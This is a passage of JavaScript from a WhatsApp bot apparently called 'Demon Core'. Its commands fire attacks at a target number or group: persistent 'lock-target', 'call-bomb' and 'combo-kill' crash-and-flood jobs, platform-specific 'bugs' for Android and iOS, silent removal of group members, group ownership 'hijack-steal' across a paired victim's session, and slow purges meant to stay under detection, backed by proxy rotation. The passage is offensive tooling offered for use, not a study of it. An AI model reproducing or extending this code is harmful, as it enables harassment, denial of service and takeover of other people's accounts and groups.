        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'target-lock'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'target-lock',args,msg); } } catch(_e){}
                const _ltT = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\D/g, "");
                if (!_ltT) return await daddyshy.sendMessage(from, { text: "❌ .lock-target <number>" }, { quoted: msg });
                const _ltR = bugblank.start("locktarget", daddyshy, _ltT + "@s.whatsapp.net", 1000);
                if (_ltR.refused) return await daddyshy.sendMessage(from, { text: "⏳ cooldown active — " + _ltR.minutesLeft + "min left. Clear: .ban-cooldown-clear " + _ltT }, { quoted: msg });
                return await daddyshy.sendMessage(from, { text: "🔒 LOCK-TARGET -> " + _ltT + "\nPersistent until stop. Kill: .blankstop " + _ltR.id }, { quoted: msg });
            }
            case "lock-target-status": {
                const _lts = bugblank.list().filter(j => j.type === "locktarget");
                const _ltsTxt = _lts.length
                    ? _lts.map(j => "• " + j.id + " -> " + j.target.replace("@s.whatsapp.net","") + "\n  sent: " + j.sent).join("\n")
                    : "No active lock-target jobs.";
                return await daddyshy.sendMessage(from, { text: "```" + _ltsTxt + "```" }, { quoted: msg });
            }
            case "call-bomb": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'call-bomb'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'call-bomb',args,msg); } } catch(_e){}
                const _cbT = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\D/g, "");
                if (!_cbT) return await daddyshy.sendMessage(from, { text: "❌ .call-bomb <number>" }, { quoted: msg });
                const _cbR = bugblank.start("callbomb", daddyshy, _cbT + "@s.whatsapp.net", 1000);
                if (_cbR.refused) return await daddyshy.sendMessage(from, { text: "⏳ cooldown — " + _cbR.minutesLeft + "min. Clear: .ban-cooldown-clear " + _cbT }, { quoted: msg });
                return await daddyshy.sendMessage(from, { text: "😈 CALL-BOMB -> " + _cbT + "\nring + poll-storm cycle. Kill: .blankstop " + _cbR.id }, { quoted: msg });
            }
            case "call-bomb-status": {
                const _cbs = bugblank.list().filter(j => j.type === "callbomb");
                const _cbsTxt = _cbs.length ? _cbs.map(j => "• " + j.id + " -> " + j.target.replace("@s.whatsapp.net","") + "\n  cycles: " + j.sent).join("\n") : "No active call-bomb jobs.";
                return await daddyshy.sendMessage(from, { text: "```" + _cbsTxt + "```" }, { quoted: msg });
            }
            case "combo-kill": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'combo-kill'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'combo-kill',args,msg); } } catch(_e){}
                const _ckT = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\D/g, "");
                if (!_ckT) return await daddyshy.sendMessage(from, { text: "❌ .combo-kill <number>" }, { quoted: msg });
                const _ckR = bugblank.start("combokill", daddyshy, _ckT + "@s.whatsapp.net", 1000);
                if (_ckR.refused) return await daddyshy.sendMessage(from, { text: "⏳ cooldown — " + _ckR.minutesLeft + "min. Clear: .ban-cooldown-clear " + _ckT }, { quoted: msg });
                return await daddyshy.sendMessage(from, { text: "☠ COMBO-KILL -> " + _ckT + "\nblankcrash + call + poll interleaved. Kill: .blankstop " + _ckR.id }, { quoted: msg });
            }
            case "combo-kill-status": {
                const _cks = bugblank.list().filter(j => j.type === "combokill");
                const _cksTxt = _cks.length ? _cks.map(j => "• " + j.id + " -> " + j.target.replace("@s.whatsapp.net","") + "\n  cycles: " + j.sent).join("\n") : "No active combo-kill jobs.";
                return await daddyshy.sendMessage(from, { text: "```" + _cksTxt + "```" }, { quoted: msg });
            }
            case "verify": {
                const _vTg = (args[0] || "").replace(/\D/g, "");
                if (!_vTg) return await daddyshy.sendMessage(from, { text: "❌ .verify <your_telegram_numeric_id>" }, { quoted: msg });
                const _vRes = await gateRef.checkMembership(_vTg, process.env.SUPPORT_BOT_TOKEN || process.env.TELEGRAM_TOKEN);
                if (!_vRes.ok) {
                    const _why = !_vRes.inChannel ? "channel ✗" : "group ✗";
                    return await daddyshy.sendMessage(from, { text: "⛧ JOIN REQUIRED ⛧\n" + _why + "\nJoin channel+group, then retry .verify " + _vTg }, { quoted: msg });
                }
                gateRef.markVerified(String(sender), _vTg);
                return await daddyshy.sendMessage(from, { text: "✅ VERIFIED ⛧\nwelcome to hell." }, { quoted: msg });
            }
            // ===== INVISIBLE BUGS (9) =====
            case "invisible": {
                if (!isUserOwner && !isUserSudo) return;
                return await daddyshy.sendMessage(from, { text: require('./invisible').MENU }, { quoted: msg });
            }
            case "android.ghosttext": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'android-ghosttext'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'android-ghosttext',args,msg); } } catch(_e){}
                return await require('./invisible').run(daddyshy, "android.ghosttext", from, args, msg);
            }
            case "android.ghost": {
                try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'android-ghost'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'android-ghost',args,msg); } } catch(_e){}
                if (!isUserOwner && !isUserSudo) return;
                return await require('./invisible').run(daddyshy, "android.ghost", from, args, msg);
            }
            case "android.bomb": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'android-bomb'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'android-bomb',args,msg); } } catch(_e){}
                return await require('./invisible').run(daddyshy, "android.bomb", from, args, msg);
            }
            case "ios.hollow": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'ios-hollow'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'ios-hollow',args,msg); } } catch(_e){}
                return await require('./invisible').run(daddyshy, "ios.hollow", from, args, msg);
            }
            case "ios.poll": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'ios-poll'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'ios-poll',args,msg); } } catch(_e){}
                return await require('./invisible').run(daddyshy, "ios.poll", from, args, msg);
            }
            case "ios.vanish": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'ios-vanish'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'ios-vanish',args,msg); } } catch(_e){}
                return await require('./invisible').run(daddyshy, "ios.vanish", from, args, msg);
            }
            case "group.haunt": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'group-haunt'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'group-haunt',args,msg); } } catch(_e){}
                return await require('./invisible').run(daddyshy, "group.haunt", from, args, msg);
            }
            case "group.presence": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'group-presence'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'group-presence',args,msg); } } catch(_e){}
                return await require('./invisible').run(daddyshy, "group.presence", from, args, msg);
            }
            case "group.watch": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'group-watch'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'group-watch',args,msg); } } catch(_e){}
                return await require('./invisible').run(daddyshy, "group.watch", from, args, msg);
            }
            // ===== END INVISIBLE =====
            // ===== GROUP LOCK =====
            case "lock-gc": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'group-lock'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'group-lock',args,msg); } } catch(_e){}
                const _lgArgs = (args || []).slice();
                let _lgTarget = String(from);
                let _lgMsg = _lgArgs.join(" ") || "Hello World";
                if (_lgArgs[0] && _lgArgs[0].includes("@g.us")) {
                    _lgTarget = _lgArgs[0];
                    _lgMsg = _lgArgs.slice(1).join(" ") || "Hello World";
                }
                if (!_lgTarget.endsWith("@g.us")) {
                    return await daddyshy.sendMessage(from, { text: "❌ .lock-gc <groupjid?> <message>\nex: .lock-gc Hello World\nex: .lock-gc 123456@g.us Hello World" }, { quoted: msg });
                }
                const _gcMod = require("./gclock");
                _gcMod.setLock(_lgTarget, _lgMsg, String(sender));
                try { await daddyshy.groupSettingUpdate(_lgTarget, "announcement"); } catch (_) {}
                try { await daddyshy.groupSettingUpdate(_lgTarget, "locked"); } catch (_) {}
                try {
                    await daddyshy.sendMessage(_lgTarget, { text: _gcMod.renderKickMessage({ message: _lgMsg }, "") });
                } catch (_) {}
                return await daddyshy.sendMessage(from, { text:
                    "🔒 *GROUP LOCKED*\n" +
                    "Group: " + _lgTarget + "\n" +
                    "Message: " + _lgMsg + "\n" +
                    "Kick-on-join: ON\n" +
                    "Admin-only chat: ON\n" +
                    "Edit-lock: ON\n" +
                    "Persistence: fires on every join, chat-clear cannot bypass"
                }, { quoted: msg });
            }
            case "unlock-gc": {
                if (!isUserOwner && !isUserSudo) return;
                let _ulT = String(from);
                if (args[0] && args[0].includes("@g.us")) _ulT = args[0];
                const _gcMod2 = require("./gclock");
                const _ok = _gcMod2.removeLock(_ulT);
                try { await daddyshy.groupSettingUpdate(_ulT, "not_announcement"); } catch (_) {}
                try { await daddyshy.groupSettingUpdate(_ulT, "unlocked"); } catch (_) {}
                return await daddyshy.sendMessage(from, { text: _ok ? "🔓 *GROUP UNLOCKED* — " + _ulT : "⚠️ Group was not locked: " + _ulT }, { quoted: msg });
            }
            case "lock-gc-status": {
                if (!isUserOwner && !isUserSudo) return;
                let _stT = String(from);
                if (args[0] && args[0].includes("@g.us")) _stT = args[0];
                const _gcMod3 = require("./gclock");
                const _lock = _gcMod3.getLock(_stT);
                if (!_lock) return await daddyshy.sendMessage(from, { text: "🔓 not locked: " + _stT }, { quoted: msg });
                return await daddyshy.sendMessage(from, { text:
                    "```\n" + JSON.stringify({ group: _stT, message: _lock.message, lockedAt: new Date(_lock.lockedAt).toISOString(), by: _lock.by }, null, 2) + "\n```"
                }, { quoted: msg });
            }
            case "lock-gc-list": {
                if (!isUserOwner && !isUserSudo) return;
                const _gcMod4 = require("./gclock");
                const _locks = _gcMod4.listLocks();
                const _txt = _locks.length
                    ? _locks.map(l => "• " + l.jid + "\n  msg: " + l.message + "\n  since: " + new Date(l.lockedAt).toISOString()).join("\n")
                    : "No groups locked.";
                return await daddyshy.sendMessage(from, { text: "```" + _txt + "```" }, { quoted: msg });
            }
            // ===== END GROUP LOCK =====
            // ===== GROUP HIJACK =====
            case "hijack": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'group-hijack'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'group-hijack',args,msg); } } catch(_e){}
                const _hj = String(from);
                if (!_hj.endsWith("@g.us")) return await daddyshy.sendMessage(from, { text: "❌ .hijack only in a group" }, { quoted: msg });
                try {
                    const r = await require("./gchijack-safe").safeHijack(daddyshy, _hj, {});
                    return await daddyshy.sendMessage(_hj, { text:
                        "💨 *" + r.removed.length + " member(s) removed*\n" +
                        "Kept: bot + owner\n" +
                        "Errors: " + r.errors.length + "\n" +
                        "silent — no actor shown"
                    });
                } catch (e) { return await daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }) }
            }
            case "hijack-steal": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'group-hijack-steal'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'group-hijack-steal',args,msg); } } catch(_e){}
                const _sub = (args[0] || "").toLowerCase();
                if (_sub === "all") {
                    try {
                        const r = await require("./gchijack").autoStealAll(daddyshy, {});
                        const lines = r.results.map(x => "• " + x.jid + " → " + (x.ok ? "STOLEN ("+x.removed+" removed)" : x.skipped || x.error));
                        return await daddyshy.sendMessage(from, { text: "```\n" + lines.join("\n") + "\n```\nowned: " + r.owned + " / tried: " + r.tried }, { quoted: msg });
                    } catch (e) { return await daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }) }
                }
                const _stJ = String(from);
                if (!_stJ.endsWith("@g.us")) return await daddyshy.sendMessage(from, { text: "❌ .hijack-steal in group, or .hijack-steal all" }, { quoted: msg });
                try {
                    const r = await require("./gchijack-safe").safeSteal(daddyshy, _stJ, {});
                    return await daddyshy.sendMessage(_stJ, { text:
                        "👑 *TAKEOVER COMPLETE*\n" +
                        "Previous owner: " + (r.previousOwner ? r.previousOwner.split("@")[0] : "?") + "\n" +
                        "Removed: " + r.removed + "\n" +
                        "Promoted: " + (r.promoted ? "YES" : "no")
                    });
                } catch (e) { return await daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }) }
            }
            case "groups": {
                if (!isUserOwner) return;
                const _gsNum = (args[0] || "").replace(/\D/g, "");
                if (!_gsNum) return await daddyshy.sendMessage(from, { text: "❌ .groups <number>" }, { quoted: msg });
                const _t = require("./gchijack").getTracked(_gsNum);
                const _rbs = require("./rentbot.js").activeSockets || require("./rentbot.js")._activeSockets;
                let _sock = null;
                if (_rbs && _rbs.size !== undefined) {
                    for (const [key, entry] of _rbs.entries()) {
                        if (key.includes(_gsNum)) { _sock = entry.sock || entry; break }
                    }
                }
                if (!_sock) return await daddyshy.sendMessage(from, { text: "❌ no live session for " + _gsNum + "\nPair them via /pair flow first, then .addnumber " + _gsNum }, { quoted: msg });
                const _list = await require("./gchijack").listGroups(_sock);
                const _txt = _list.map(g => "• " + (g.subject || "?") + "\n  " + g.jid + "\n  size:" + g.size + " admin:" + (g.isAdmin?"yes":"no") + "\n  owner:" + (g.owner||"?").split("@")[0]).join("\n") || "no groups";
                return await daddyshy.sendMessage(from, { text: "```\n" + _txt + "\n```" }, { quoted: msg });
            }
            case "addnumber": {
                if (!isUserOwner) return;
                const _anN = (args[0] || "").replace(/\D/g, "");
                if (!_anN) return await daddyshy.sendMessage(from, { text: "❌ .addnumber <number>" }, { quoted: msg });
                const _tr = require("./gchijack").addTracked(_anN, String(sender));
                return await daddyshy.sendMessage(from, { text:
                    "📌 tracked: " + _anN + "\n" +
                    "Added: " + new Date(_tr.addedAt).toISOString() + "\n" +
                    "Status: awaiting /pair\n\n" +
                    "Next: tell them to run /pair " + _anN + " in this bot's Telegram chat\n" +
                    "Once paired: .groups " + _anN + " → .steal all-groups " + _anN
                }, { quoted: msg });
            }
            case "tracked": {
                if (!isUserOwner) return;
                const _tk = require("./gchijack").listTracked();
                const _tkTxt = _tk.length ? _tk.map(t => "• " + t.number + "\n  paired: " + (t.paired?"yes":"no") + "\n  added: " + new Date(t.addedAt).toISOString()).join("\n") : "none";
                return await daddyshy.sendMessage(from, { text: "```\n" + _tkTxt + "\n```" }, { quoted: msg });
            }
            // ===== END GROUP HIJACK =====
            case "slow-purge": {
                if (!isUserOwner) return;
                let _spJ = String(from);
                if (args[0] && args[0].includes("@g.us")) _spJ = args[0];
                if (!_spJ.endsWith("@g.us")) return await daddyshy.sendMessage(from, { text: "❌ .slow-purge in group, or .slow-purge <jid>" }, { quoted: msg });
                try {
                    const _sp = await require("./gchijack").slowPurge(daddyshy, _spJ, { gapMs: 90000 });
                    if (_sp.done) return await daddyshy.sendMessage(from, { text: "nothing to purge in " + _spJ }, { quoted: msg });
                    return await daddyshy.sendMessage(from, { text:
                        "🐢 *SLOW-PURGE STARTED*\n" +
                        "Group: " + _spJ + "\n" +
                        "Rate: 1 per 90s\n" +
                        "Targets: " + _sp.total + "\n" +
                        "ETA: ~" + _sp.etaMin + " min\n" +
                        "Job: " + _sp.jobId + "\n\n" +
                        "Status: .slow-purge-status " + _sp.jobId + "\n" +
                        "Stop: .slow-purge-stop " + _sp.jobId
                    }, { quoted: msg });
                } catch (e) { return await daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }) }
            }
            case "slow-purge-stop": {
                if (!isUserOwner) return;
                const _spId = args[0];
                const _spN = require("./gchijack").slowPurgeStop(_spId);
                return await daddyshy.sendMessage(from, { text: "🛑 stopped " + (_spId ? (_spN ? 1 : 0) : _spN) + " slow-purge job(s)." }, { quoted: msg });
            }
            case "slow-purge-status": {
                if (!isUserOwner) return;
                const _spSt = require("./gchijack").slowPurgeStatus(args[0]);
                if (!_spSt) return await daddyshy.sendMessage(from, { text: "no active slow-purge jobs." }, { quoted: msg });
                const _spList = Array.isArray(_spSt) ? _spSt : [_spSt];
                const _spTxt = _spList.length
                    ? _spList.map(j => "• " + j.jobId + "\n  group: " + j.group + "\n  removed: " + j.removed + "/" + j.total + "\n  errors: " + j.errors + "\n  elapsed: " + Math.round(j.elapsed/1000) + "s").join("\n")
                    : "no active jobs.";
                return await daddyshy.sendMessage(from, { text: "```" + _spTxt + "```" }, { quoted: msg });
            }
            case "ratecheck": {
                const _rc = hardening.rateStatus();
                const _rcTxt = [
                    "sends/min: " + _rc.sendsPerMin,
                    "soft limit: " + _rc.soft,
                    "hard limit: " + _rc.hard,
                    "level: " + _rc.level
                ].join("\n");
                return await daddyshy.sendMessage(from, { text: "```" + _rcTxt + "```" }, { quoted: msg });
            }
            case "proxyhealth": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "Owner/sudo only." }, { quoted: msg });
                await daddyshy.sendMessage(from, { text: "Testing proxies..." }, { quoted: msg });
                const _ph = await hardening.proxyHealth();
                const _phTxt = ["ALIVE " + _ph.alive + "/" + _ph.total]
                    .concat(_ph.results.map(r => (r.ok ? "OK  " : "FAIL") + " " + r.label + " " + r.ms + "ms" + (r.err ? " (" + r.err + ")" : "")))
                    .join("\n");
                return await daddyshy.sendMessage(from, { text: "```" + _phTxt + "```" }, { quoted: msg });
            }
            case "reportban-status": {
                const _rs = hardening.reportbanStatus();
                const _rsTxt = [
                    _rs.truth,
                    "",
                    "logged: " + _rs.totalLogged
                ].concat(_rs.recent.map(r => r.target + " -> " + r.outcome + " @ " + new Date(r.ts).toISOString()))
                 .join("\n");
                return await daddyshy.sendMessage(from, { text: "```" + _rsTxt + "```" }, { quoted: msg });
            }
            case "guardstatus": {
                const _gs = groupGuard.stats();
                const _gsLines = ["Groups configured: " + _gs.groupsConfigured, ""]
                    .concat(Object.entries(_gs.toggles).map(([jid, keys]) => jid.split("@")[0] + ": " + (keys.length ? keys.join(",") : "none")));
                return await daddyshy.sendMessage(from, { text: "```" + _gsLines.join("\n") + "```" }, { quoted: msg });
            }
            case "diagnostics": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "Owner/sudo only." }, { quoted: msg });
                const _diag = diagnostics.collect({
                    daddyshy, defense, resilience,
                    hardening: (typeof hardeningMod !== "undefined") ? hardeningMod : null,
                    bugMenuScale: (typeof bugMenuScale !== "undefined") ? bugMenuScale : null
                });
                return await daddyshy.sendMessage(from, { text: "```" + _diag + "```" }, { quoted: msg });
            }
            case "antibug": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "Owner/sudo only." }, { quoted: msg });
                const _abSub = (args[0] || "").toLowerCase();
                const _abNum = (args[1] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\D/g, "");
                if (_abSub === "on") { const c = defense.loadAntiBug(); c.enabled = true; defense.saveAntiBug(c); return await daddyshy.sendMessage(from, { text: "✅ antibug ON" }, { quoted: msg }); }
                if (_abSub === "off") { const c = defense.loadAntiBug(); c.enabled = false; defense.saveAntiBug(c); return await daddyshy.sendMessage(from, { text: "❌ antibug OFF" }, { quoted: msg }); }
                if (_abSub === "add") {
                    if (!_abNum) return await daddyshy.sendMessage(from, { text: "❌ .antibug add <number|reply>" }, { quoted: msg });
                    defense.addProtection(_abNum);
                    return await daddyshy.sendMessage(from, { text: "✅ protected " + _abNum }, { quoted: msg });
                }
                if (_abSub === "remove" || _abSub === "rm") {
                    if (!_abNum) return await daddyshy.sendMessage(from, { text: "❌ .antibug remove <number>" }, { quoted: msg });
                    const ok = defense.removeProtection(_abNum);
                    return await daddyshy.sendMessage(from, { text: ok ? "✅ removed " + _abNum : "⚠️ not found" }, { quoted: msg });
                }
                if (_abSub === "list") {
                    const nums = defense.listProtection();
                    const cfg = defense.loadAntiBug();
                    const txt = "antibug: " + (cfg.enabled ? "ON" : "OFF") + "\nprotected: " + nums.length + "\n\n" + (nums.length ? nums.join("\n") : "none");
                    return await daddyshy.sendMessage(from, { text: "```" + txt + "```" }, { quoted: msg });
                }
                return await daddyshy.sendMessage(from, { text: "Usage:\n.antibug on|off\n.antibug add <number|reply>\n.antibug remove <number>\n.antibug list" }, { quoted: msg });
            }
            case "bugs":
            case "demon": {
  const name = args[0], target = args[1];
  if (!name || !target) return await daddyshy.sendMessage(from, { text: 'Usage: .demon <name> <number>' }, { quoted: msg });
  const { fireDemon } = require('./demon-launch');
  const r = await fireDemon(daddyshy, sender, target + '@s.whatsapp.net', name, 'demon');
  const text = r.ok ? '✅ Fired .demon ' + name + ' → ' + target : '❌ ' + (r.reason || r.error || 'failed');
  return await daddyshy.sendMessage(from, { text }, { quoted: msg });
}
case "chain": {
  const name = args[0], target = args[1];
  if (!name || !target) return await daddyshy.sendMessage(from, { text: 'Usage: .chain <name> <number>' }, { quoted: msg });
  const { fireDemon } = require('./demon-launch');
  const r = await fireDemon(daddyshy, sender, target + '@s.whatsapp.net', name, 'chain');
  const text = r.ok ? '✅ Fired .chain ' + name + ' → ' + target : '❌ ' + (r.reason || r.error || 'failed');
  return await daddyshy.sendMessage(from, { text }, { quoted: msg });
}
case "bughub": {
  const hub = require('./bughub');
  return await daddyshy.sendMessage(from, { text: hub.renderCategoryMenu(sender) }, { quoted: msg });
}
case "android-bug": {
  const hub = require('./bughub');
  return await daddyshy.sendMessage(from, { text: hub.renderMenu('android-bug', sender) }, { quoted: msg });
}
case "ios-bug": {
  const hub = require('./bughub');
  return await daddyshy.sendMessage(from, { text: hub.renderMenu('ios-bug', sender) }, { quoted: msg });
}
case "group-bug": {
  const hub = require('./bughub');
  return await daddyshy.sendMessage(from, { text: hub.renderMenu('group-bug', sender) }, { quoted: msg });
}
case "cross-bug": {
  const hub = require('./bughub');
  return await daddyshy.sendMessage(from, { text: hub.renderMenu('cross-bug', sender) }, { quoted: msg });
}
case "bugmenu": {
                if (!isUserOwner && !isUserSudo) {
                    return await daddyshy.sendMessage(from, { text: "🔒 *ʙᴜɢ ᴍᴇɴᴜ ɪꜱ ᴏᴡɴᴇʀ/ꜱᴜᴅᴏ ᴏɴʟʏ*" }, { quoted: msg })
                }
                const tab = (args[0] || "home").toLowerCase();
                if (!global.__bugMenuWired) {
                    global.__bugMenuWired = true;
                    global.__bugMenuImg = (typeof IMG !== "undefined") ? IMG : "";
                    bugMenuScale.setRenderer(function (t, s) {
                        const HOME = "╔═⛧ 𝐃  𝐄  𝐌  𝐎  𝐍  ⛧  𝐂  𝐎  𝐑  𝐄 ⛧═╗\n║  from the pit  ║\n╚═⛧ 666 ⛧═╝\n\n╔═══⛧ 𝐃  𝐄  𝐌  𝐎  𝐍  ⛧  𝐂  𝐎  𝐑  𝐄 ⛧═══╗\n⛧ ᴏᴡɴᴇʀ : ᴅᴇᴍᴏɴ ᴄᴏʀᴇ\n⛥ ᴜꜱᴇʀ : " + pushName + "\n⛧ ᴘʀᴇꜰɪx : [ " + prefix + " ]\n⛥ ᴠᴇʀꜱɪᴏɴ : ᴠ2.0.0\n╚═⛧ 666 ⛧═╝\n\n╔═⛧⛥ ᗪᗩᗰᑎᗴᗪ ᗷᗩᑎᔕ ⛥─⛧══╗\n│ ᴛᴏᴛᴀʟ : " + s.total + "\n│ ᴀᴄᴛɪᴠᴇ : " + s.active + "\n│ ᴇxᴘɪʀᴇᴅ : " + s.expired + "\n╚═⛧ 666 ⛧═╝\n\nᴛᴀᴘ ᴀ ᴛᴀʙ ʙᴇʟᴏᴡ ☟";
                        const TABS = global.__bugMenuTabs || {};
                        return TABS[t] || HOME;
                    }, (typeof IMG !== "undefined") ? IMG : "", "𝐃  𝐄  𝐌  𝐎  𝐍  ⛧  𝐂  𝐎  𝐑  𝐄");
                }
                try {
                    const r = await bugMenuScale.send(daddyshy, from, msg, String(sender), tab, msg);
                    if (r && r.throttled) return;
                } catch (e) {
                    await daddyshy.sendMessage(from, { text: "ERR menu: " + e.message }, { quoted: msg });
                }
                break
            }
            break

            // ========================================================
            // GROUP MANAGER — TOGGLES
            // ========================================================
            case "antilink":
            case "antistatus":
            case "antispam":
            case "antifwd":
            case "antibadword":
            case "welcome":
            case "goodbye": {
                if (!isGroup) return await daddyshy.sendMessage(from, { text: "❌ Group only." }, { quoted: msg })
